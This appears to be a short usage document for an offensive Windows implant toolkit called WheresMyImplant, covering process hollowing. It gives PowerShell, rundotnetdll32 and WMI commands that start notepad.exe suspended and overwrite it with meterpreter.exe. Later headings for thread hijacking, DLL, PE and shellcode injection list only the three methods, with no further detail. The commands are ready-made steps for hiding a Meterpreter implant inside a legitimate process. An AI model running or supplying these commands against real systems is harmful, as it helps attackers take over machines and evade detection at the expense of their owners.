# Process Hollowing
## Overview
This technique starts a suspended process, then overwrites the suspended process with a new PE
* PowerShell Usage:<br>
`[System.Reflection.Assembly]::LoadFile("WheresMyImplant.dll")`<br>
`[WheresMyImplant.Implant]::HollowProcess("notepad.exe", "meterpreter.exe")`
* rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Implant,HollowProcess notepad.exe,meterpreter.exe`
* WMI <br>
`Invoke-CimMethod -ClassName Win32_Implant -Name InjectDll -Arguments @{` <br>
     `target = "notepad.exe";`<br> 
     `replacement = "meterpreter.exe";`<br> 
`};`
# Thread Hijacking
* PowerShell
* rundotnetdll32
* WMI
# Dll Injection
* PowerShell
* rundotnetdll32
* WMI
# PE Injection
* PowerShell
* rundotnetdll32
* WMI
# Shell Code Injection
* PowerShell
* rundotnetdll32
* WMI